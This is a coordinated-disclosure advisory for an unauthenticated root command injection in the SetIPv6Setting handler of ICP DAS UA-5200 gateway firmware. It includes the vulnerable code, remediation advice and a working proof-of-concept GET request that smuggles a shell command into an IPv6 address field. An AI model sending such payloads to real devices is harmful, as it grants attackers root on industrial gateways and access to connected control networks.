# [CVE-TBD] ICP DAS UA-5200 1.4.6.0 Unauthenticated OS Command Injection in SetIPv6Setting Handler

## VulDB Submission Fields

- Vendor: ICP DAS
- Product: UA-5200
- Version or Commit: 1.4.6.0
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/icpdas-ua-5200/05-setipv6setting-command-injection
- Description:

```
The SetIPv6Setting CGI handler of ICP DAS UA-5200 firmware v1.4.6.0 (UA-5231, OS image build 2025-06-27, tested) concatenates IPv6 address fields from ParameterArray into the shell command "/usr/lib/connman/test/set-ipv6-method " + Cable_1 + " manual " + Parameter[2] + " " + Parameter[3] + " " + Parameter[4] + " disabled" and passes it to child_process.execSync in /app/Web/Server/ArmAngstromInstructionSet.js without quoting. When the first element is "static", a semicolon in Parameter[2] terminates the helper invocation and executes an arbitrary shell command. The /CGI endpoint performs no authentication and the Node.js service runs as root. Reproduction: GET /CGI?RestApi=SetIPv6Setting&ParameterArray=static%24dhcp%24::1%3Bid%3E%2Fdev%2Fshm%2Fpoc%3B%23%2464%24::1%24::1%2464%24::1 returns false while executing id, and GET /DownloadFile/poc returns "uid=0(root) gid=0(root) groups=0(root)". The same handler and concatenation are present in the current v1.5.6.5 package, where the same request also executes id as root. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The IPv6 configuration page passes address, prefix and gateway values to the vendor helper `set-ipv6-method`. The handler builds one shell command line by string concatenation and executes it with `execSync`. None of the fields are quoted or validated, so a semicolon in the address field executes an arbitrary command. The dispatcher is unauthenticated and the Node.js process runs as root.

### Affected Product and Firmware

- Vendor: ICP DAS Co., Ltd.
- Product: UA-5200 series IIoT edge gateway (the tested unit reports UA-5231)
- Firmware: OS image v1.4.6.0, build date 2025-06-27, SHA-256 `8168db265090cd5e2a2fff0ffb8295c6e632ac15362b57b30d6f3bae158347d4`
- Handler: `_SetIPv6Setting_` in `/app/Web/Server/ArmAngstromInstructionSet.js`; dispatcher `/app/Web/app.js`.
- The same handler and the same string concatenation are present in the vendor's current v1.5.6.5 package (application files dated 2026-06-10, package SHA-256 `6dd62463e43994a9f83a224f5949239c16615465fe7de302c14c4cefc04cca35`); the PoC was reproduced with that package's web application code.

### Vulnerability Details and Root Cause

```js
// /app/Web/Server/ArmAngstromInstructionSet.js (v1.4.6.0)
ArmAngstromInstructionSet.prototype._SetIPv6Setting_ = function (Parameter) {
  ...
  if (Parameter[0] == "dhcp") {
    result = execSync("/usr/lib/connman/test/set-ipv6-method " + Cable_1 + " auto");
  }
  else if (Parameter[0] == "static") {
    result = execSync("/usr/lib/connman/test/set-ipv6-method " + Cable_1 + " manual " + Parameter[2] + " " + Parameter[3] + " " + Parameter[4] + " disabled");
  }
  ...
```

`Parameter` is the array produced by splitting the `ParameterArray` query value on `$`. The address, prefix length and gateway values are inserted directly into a `/bin/sh -c` command line. A `;` in `Parameter[2]` starts a new command, and the trailing `#` comments out the fixed ` disabled` suffix and the remaining arguments. The `/CGI` route performs no authentication and the Node.js application runs as root.

### Vulnerable Component / Function / Call Chain

```
HTTP GET /CGI?RestApi=SetIPv6Setting&ParameterArray=<payload>
  -> app.js: app.get('/CGI', ...)                       (no authentication)
  -> CommandFunction["SetIPv6Setting"](ParameterArray)
  -> ArmAngstromInstructionSet._SetIPv6Setting_(Parameter)
  -> child_process.execSync('/usr/lib/connman/test/set-ipv6-method ' + Cable_1 + ' manual ' + Parameter[2] + ...)
  -> /bin/sh -c  ->  ';' + '#'  ->  arbitrary command as root
```

The same handler is also bound to the Socket.IO event `SetIPv6Setting`.

### Authentication Requirements and Attack Conditions

- No authentication is required on `/CGI`.
- The device's HTTP management port must be reachable.
- The attacker only needs to set the first element to `static` so that the vulnerable branch is taken; the interface that is configured already exists on the device.

### Proof of Concept and Reproduction

Step 1:

```
GET /CGI?RestApi=SetIPv6Setting&ParameterArray=static%24dhcp%24::1%3Bid%3E%2Fdev%2Fshm%2Fpoc%3B%23%2464%24::1%24::1%2464%24::1 HTTP/1.1
Host: <host>
Connection: close
```

Expected response: `false` (the helper does not report a new configuration), while the injected `id` command has already run.

Step 2:

```
GET /DownloadFile/poc HTTP/1.1
Host: <host>
Connection: close
```

Expected response body: `uid=0(root) gid=0(root) groups=0(root)`.

Normal-input control: `GET /CGI?RestApi=SetIPv6Setting&ParameterArray=static%24dhcp%2464%2464%24::%24::` returns `false` and does not create `/dev/shm/poc`.

### Observed Results and Evidence

In an isolated rehosting of the vendor OS image, Step 1 returned `false` and Step 2 returned exactly `uid=0(root) gid=0(root) groups=0(root)`. The same request against the v1.5.6.5 web application produced the same result. No authentication header or cookie was sent.

### Security Impact

Unauthenticated root command execution on the gateway. The attacker can read and modify configuration and project files, disable the industrial runtime, install persistence and pivot into the connected control network.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
- CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8)

### Related CVEs / Novelty Analysis

CVE-2026-84059 covers command injection in the `SetHostname` handler. Public advisories for the sibling UA-2200 model cover the LAN IPv4 static-address handlers (`Lan1_SetIpv4StaticIp`, `Lan2_SetIpv4StaticIp`), not the IPv6 handler. This report is a separate function (`SetIPv6Setting`), a separate command construction (`set-ipv6-method` with IPv6 fields) and a separate sink. No public advisory or code reference for this handler was found in CVE/NVD records or public code search.

### Suggested Remediation

- Do not build shell command lines from request data. Use `execFile('/usr/lib/connman/test/set-ipv6-method', [iface, 'manual', addr, prefix, gw, 'disabled'])`.
- Validate each field as an IPv6 address, a prefix length (0-128) and an IPv6 gateway before use.
- Require authentication on `/CGI` and Socket.IO command events.
- Run the web service as an unprivileged user.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested (CVE-TBD). This directory is the public advisory.
